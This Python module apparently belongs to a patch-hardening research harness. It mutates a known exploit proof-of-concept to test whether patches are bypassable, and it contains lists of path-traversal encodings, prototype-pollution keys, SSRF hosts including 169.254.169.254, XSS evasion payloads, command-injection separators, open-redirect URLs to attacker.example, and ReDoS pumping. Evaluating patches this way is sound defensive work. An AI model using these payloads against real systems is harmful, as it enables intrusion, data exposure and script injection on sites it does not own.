"""Non-LLM attacker: class-aware mutation of a known exploit's string leaves.

Used as an independent held-out attacker when measuring whether a patch is
bypassable. It shares no blind spots with any language model, which makes it a
useful control for "monoculture" effects between LLM red and blue agents.
"""

from __future__ import annotations

import itertools
import json
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

# ----------------------------------------------------------------- string transforms

def _pct(s, safe=""):
    return urllib.parse.quote(s, safe=safe)


PATH_TRANSFORMS = [
    lambda s: s.replace("../", "..\\"),
    lambda s: s.replace("../", "..%2f"),
    lambda s: s.replace("../", "%2e%2e/"),
    lambda s: s.replace("../", "%2e%2e%2f"),
    lambda s: s.replace("../", "%252e%252e%252f"),
    lambda s: s.replace("../", "..%5c"),
    lambda s: s.replace("../", "....//"),
    lambda s: s.replace("../", "..././"),
    lambda s: s.replace("../", "..;/"),
    lambda s: s.replace("../", "%c0%ae%c0%ae/"),
    lambda s: s.replace("../", "‥/"),
    lambda s: s.replace("../", "..∕"),
    lambda s: s.replace("../", "../" + "./"),
    lambda s: s.replace("../", ".%00./"),
    lambda s: "/" + s,
    lambda s: "./" + s,
    lambda s: s.replace("/", "//"),
    lambda s: s.replace("../", "..%00/"),
    lambda s: s + "%00.html",
    lambda s: s + "\x00.html",
    lambda s: s.replace("..", "%2E%2E"),
    lambda s: _pct(s),
    lambda s: _pct(_pct(s)),
]

PROTO_KEY_SWAPS = [
    ("__proto__", "constructor.prototype"),
    ("__proto__", "constructor[prototype]"),
    ("__proto__", "__pro__proto__to__"),
    ("__proto__", "__PROTO__"),
    ("__proto__", "\\u005f\\u005fproto\\u005f\\u005f"),
    ("__proto__", "[\"__proto__\"]"),
    ("__proto__", "__proto__ "),
    ("constructor.prototype", "__proto__"),
    ("constructor", "constructor​"),
]

SSRF_HOSTS = ["127.0.0.1", "127.1", "0x7f000001", "2130706433", "0177.0.0.1", "0x7f.0.0.1", "localhost",
              "localhost.", "[::1]", "[::ffff:127.0.0.1]", "[0:0:0:0:0:ffff:7f00:1]", "0.0.0.0", "0",
              "127.000.000.001", "[::ffff:7f00:1]", "LOCALHOST", "127.0.0.1.nip.io", "①②⑦.0.0.1"]

XSS_PAYLOADS = [
    "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>", "<svg><script>alert(1)</script></svg>",
    "<a href=\"javascript:alert(1)\">x</a>", "<a href=\"jav&#x09;ascript:alert(1)\">x</a>",
    "<a href=\"&#106;avascript:alert(1)\">x</a>", "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>", "<details open ontoggle=alert(1)>",
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">", "<svg><a xlink:href=\"javascript:alert(1)\"><text>x</text></a></svg>",
    "<form><button formaction=javascript:alert(1)>x</button></form>", "<IMG SRC=x OnErRoR=alert(1)>",
    "<img src=x onerror\x0c=alert(1)>", "<svg><animate attributeName=href to=javascript:alert(1) />",
    "<style><img src=x onerror=alert(1)></style>", "<textarea><img src=x onerror=alert(1)></textarea>",
    "<template><img src=x onerror=alert(1)></template>", "<!--><img src=x onerror=alert(1)>-->",
    "<scr<script>ipt>alert(1)</script>", "<object data=\"javascript:alert(1)\">",
]

CMD_SEPARATORS = ["; touch PWNED", "&& touch PWNED", "| touch PWNED", "$(touch PWNED)", "`touch PWNED`",
                  "\ntouch PWNED", "\r\ntouch PWNED", "; touch${IFS}PWNED", "|| touch PWNED", "& touch PWNED &",
                  "'; touch PWNED; '", "\"; touch PWNED; \"", "--help; touch PWNED"]

# host-agnostic open-redirect / SSRF payloads (no loopback literal required in the PoC)
REDIRECT_HOSTS = ["attacker.example", "evil.example", "127.0.0.1", "localhost", "169.254.169.254", "[::1]"]
REDIRECT_PAYLOADS = [
    "//{h}", "//{h}/", "/\\{h}", "\\/\\/{h}", "/%2f{h}", "/%5c{h}", "https://{h}", "http://{h}",
    "https:/{h}", "https:{h}", "////{h}", "/.{h}", "//{h}%2f..", "//{h}@trusted.example",
    "https://trusted.example@{h}", "//google.com@{h}", "/%09/{h}", "//{h}#trusted.example",
    "//{h}?trusted.example", "http://{h}\t.trusted.example",
]


def _urlish(s: str) -> bool:
    return isinstance(s, str) and 0 < len(s) < 4096 and ("/" in s or "://" in s or "." in s)


def _host_component(s: str):
    try:
        u = urllib.parse.urlsplit(s if "://" in s else "//" + s.lstrip("/"))
        return u.hostname
    except ValueError:
        return None


def _redirect_variants(s: str):
    """Open-redirect / allowlist-bypass payloads, independent of the PoC's literal host."""
    seen = set()
    for h in REDIRECT_HOSTS:
        for p in REDIRECT_PAYLOADS:
            v = p.replace("{h}", h)
            if v not in seen:
                seen.add(v)
                yield v
    # structural smuggling: keep the PoC's real target host, move an allowed token elsewhere
    if "?" in s:
        base, _, q = s.partition("?")
        for v in (base + "#" + q, base + "/" + q, base + ";" + q, base + "?x=" + q,
                  base + "?" + q + "&" + q, base + "#/" + q, base + "?url=//" + q):
            if v not in seen:
                seen.add(v); yield v
    for sep in ("?url=", "?u=", "?next=", "?redirect=", "?dest=", "?to=", "?returnUrl="):
        if sep in s:
            for alt in ("#url=", "&url=", "/", "?url=https://", "?url=//"):
                v = s.replace(sep, alt, 1)
                if v not in seen:
                    seen.add(v); yield v
    if "://" in s:
        scheme, _, rest = s.partition("://")
        for v in (scheme + ":///" + rest, scheme + "://" + rest.upper()):
            if v not in seen:
                seen.add(v); yield v


def _repeat_core(s: str):
    """(char, run-length) of the longest single-character run in s."""
    best_ch, best = "", 0
    i = 0
    while i < len(s):
        j = i
        while j < len(s) and s[j] == s[i]:
            j += 1
        if j - i > best:
            best_ch, best = s[i], j - i
        i = j
    return best_ch, best


def _redos_pump(s: str, max_bytes: int):
    """Amplify the repeated core of a ReDoS seed, keeping surrounding structure.

    Emits runs of several lengths spanning up to the oracle's byte ceiling, plus a
    few alternate fill characters. Catastrophic backtracking is super-linear, so
    length variants that differ from the PoC still exceed the time threshold while
    proving the effect oracle is not keyed to one exact byte string.
    """
    outs = []
    ch, rl = _repeat_core(s)
    if not ch or rl < 3:
        if 0 < len(s) < max_bytes:                 # no single-char run: repeat whole seed
            reps = max(2, (max_bytes - 1) // len(s))
            outs.append((s * reps)[: max_bytes - 1])
        return outs
    pos = s.index(ch * rl)
    prefix, suffix = s[:pos], s[pos + rl:]
    room = max_bytes - len(prefix) - len(suffix) - 1
    if room < 8:
        return outs
    sizes = sorted({min(room, v) for v in (rl, room, room // 2, (room * 3) // 4, 40000, 8000)
                    if 8 <= min(room, v)})
    for n in sizes:                                 # same fill char, several lengths
        outs.append(prefix + ch * n + suffix)
    big = min(room, max(rl, (room * 3) // 4))
    for fill in ("b", "0", "."):                    # alternate fills at a known-triggering length
        if fill != ch:
            outs.append(prefix + fill * big + suffix)
    return outs


def _string_leaves(v, path=()):
    if isinstance(v, str):
        yield path, v
    elif isinstance(v, list):
        for i, x in enumerate(v):
            yield from _string_leaves(x, path + (i,))
    elif isinstance(v, dict):
        for k, x in v.items():
            yield from _string_leaves(x, path + (k,))


def _set(v, path, new):
    if not path:
        return new
    v = json.loads(json.dumps(v))
    cur = v
    for p in path[:-1]:
        cur = cur[p]
    cur[path[-1]] = new
    return v


def _rename_keys(v, old, new):
    if isinstance(v, list):
        return [_rename_keys(x, old, new) for x in v]
    if isinstance(v, dict):
        out = {}
        for k, x in v.items():
            k2 = k.replace(old, new) if old in k else k
            x2 = _rename_keys(x, old, new)
            if "." in k2 and old in k and not k2.startswith("["):
                # dotted key -> nested object, e.g. constructor.prototype
                parts = k2.split(".")
                nest = x2
                for p in reversed(parts[1:]):
                    nest = {p: nest}
                out[parts[0]] = nest
            else:
                out[k2] = x2
        return out
    return v


def _pp_payload(v):
    """Find the dict an exploit tries to merge into a prototype."""
    if isinstance(v, dict):
        if "__proto__" in v and isinstance(v["__proto__"], dict):
            return v["__proto__"]
        c = v.get("constructor")
        if isinstance(c, dict) and isinstance(c.get("prototype"), dict):
            return c["prototype"]
        for x in v.values():
            r = _pp_payload(x)
            if r is not None:
                return r
    if isinstance(v, list):
        for x in v:
            r = _pp_payload(x)
            if r is not None:
                return r
    return None


def _pp_shapes(payload: dict) -> list:
    return [
        {"__proto__": payload},
        {"constructor": {"prototype": payload}},
        {"a": {"__proto__": payload}},
        {"a": {"constructor": {"prototype": payload}}},
        [{"__proto__": payload}],
        {"__proto__": {"__proto__": payload}},
        {"prototype": payload},
    ]


PP_PATHS = ["__proto__.{k}", "constructor.prototype.{k}", "__proto__[{k}]", "[\"__proto__\"][\"{k}\"]",
            "a.__proto__.{k}", "constructor[prototype][{k}]", "__proto__/{k}", "constructor/prototype/{k}"]


def mutants(poc: dict, vuln_class: str, entries: list[str] | None = None, limit: int = 400,
            max_input_bytes: int = 100000) -> list[dict]:
    """Generate candidate variant exploits from a PoC (pure data -> pure data).

    ``max_input_bytes`` is the size ceiling the target accepts (from the task's
    oracle, when known); ReDoS amplification stays at or below it so pumped
    variants are valid rather than rejected for being oversized."""
    args = poc.get("args", [])
    out: list[dict] = []
    seen = set()

    def add(a, entry=None):
        e = {"entry": entry or poc["entry"], "args": a}
        k = json.dumps(e, sort_keys=True)
        if k not in seen:
            seen.add(k)
            out.append(e)

    cls = (vuln_class or "").lower()
    leaves = list(_string_leaves(args))
    if "traversal" in cls or "zip" in cls or "path" in cls:
        for (path, s), tf in itertools.product(leaves, PATH_TRANSFORMS):
            try:
                add(_set(args, path, tf(s)))
            except Exception:  # noqa: BLE001
                pass
    if "proto" in cls:
        payload = _pp_payload(args)
        if payload is not None:
            for i, a in enumerate(args):
                if _pp_payload(a) is not None:
                    for shape in _pp_shapes(payload):
                        add(_set(args, (i,), shape))
        for path, s in leaves:
            if "proto" in s:
                k = next(iter(payload)) if payload else "polluted"
                for tmpl in PP_PATHS:
                    add(_set(args, path, tmpl.format(k=k)))
        for old, new in PROTO_KEY_SWAPS:
            add(_rename_keys(args, old, new))
            for path, s in leaves:
                if old in s:
                    add(_set(args, path, s.replace(old, new)))
    if "ssrf" in cls or "redirect" in cls:
        for path, s in leaves:
            if not _urlish(s):
                continue
            for v in _redirect_variants(s):            # host-agnostic open-redirect / allowlist-bypass
                add(_set(args, path, v))
            h0 = _host_component(s)                     # swap the URL's host component wholesale
            if h0 and len(h0) > 1:
                for nh in SSRF_HOSTS + REDIRECT_HOSTS:
                    add(_set(args, path, s.replace(h0, nh, 1)))
            for h in SSRF_HOSTS:                        # original loopback-literal swaps
                for loop in ("127.0.0.1", "localhost"):
                    if loop in s:
                        add(_set(args, path, s.replace(loop, h)))
    if "xss" in cls or "sanit" in cls or "html" in cls:
        for path, _s in leaves:
            for p in XSS_PAYLOADS:
                add(_set(args, path, p))
    if "command" in cls or "injection" in cls or "rce" in cls or "code" in cls:
        for path, s in leaves:
            base = s.split(";")[0].split("&")[0].split("|")[0].split("$(")[0].split("`")[0]
            for sep in CMD_SEPARATORS:
                add(_set(args, path, base + sep))
    if "redos" in cls or "dos" in cls:
        mib = max(16, int(max_input_bytes or 100000))
        for path, s in leaves:
            # The oracle rejects on _arg_bytes(args) = serialized UTF-8 bytes of
            # the WHOLE args array, not on this leaf's length. Budget the pump by
            # the room left after the rest of the structure (brackets, commas,
            # sibling args, the leaf's own quotes), so near-ceiling mutants stay
            # valid instead of being discarded as "input too large".
            overhead = len(json.dumps(_set(args, path, ""), ensure_ascii=False).encode("utf-8"))
            budget = max(16, mib - overhead - 2)       # -2 slack for escaping
            for factor in (2, 4, 8):
                if 8 <= len(s) * factor <= min(20000, budget):
                    add(_set(args, path, s * factor))
            if len(s) > 4 and 3 * (len(s) // 2) + 1 <= budget:
                mid = len(s) // 2
                for c in ("!", "\x00", " ", "@", "a", "\n"):
                    add(_set(args, path, s[:mid] * 3 + c))
            for pumped in _redos_pump(s, budget):      # amplify the repeated core up to the oracle ceiling
                add(_set(args, path, pumped))
    # entry-point variants: same data, sibling entry points
    for e in entries or []:
        if e != poc["entry"]:
            add(args, entry=e)
    return out[:limit]


def split_mutants(cands: list[dict], which: str | None) -> list[dict]:
    """Deterministic disjoint partition of a mutant list into held-out attackers.

    ``train`` and ``eval`` are interleaved (even/odd index) so each half still
    spans every mutation family, but no mutant appears in both. Used to give a
    tool-assisted ("team") hardening loop an automated breaker (``train``) while
    scoring it against a genuinely held-out attacker (``eval``) it never saw.
    """
    if which in (None, "all"):
        return cands
    want_even = which == "train"
    return [e for i, e in enumerate(cands) if (i % 2 == 0) == want_even]


def fuzz(run_one, poc: dict, vuln_class: str, entries: list[str] | None = None, workers: int = 4,
         limit: int = 400, which: str | None = None, max_input_bytes: int = 100000) -> dict:
    """run_one(exploit) -> Verdict. Returns the exploits that showed the effect.

    ``which`` selects a held-out split of the mutation families: None/"all" (every
    mutant), "train" or "eval" (disjoint halves). ``max_input_bytes`` is the target's
    accepted size ceiling (from the task oracle) so ReDoS variants stay valid."""
    cands = split_mutants(mutants(poc, vuln_class, entries, limit, max_input_bytes), which)
    hits = []
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for e, v in zip(cands, ex.map(run_one, cands)):
            if v.valid and v.effect:
                hits.append({"exploit": e, "reasons": v.reasons})
    return {"tried": len(cands), "hits": hits}
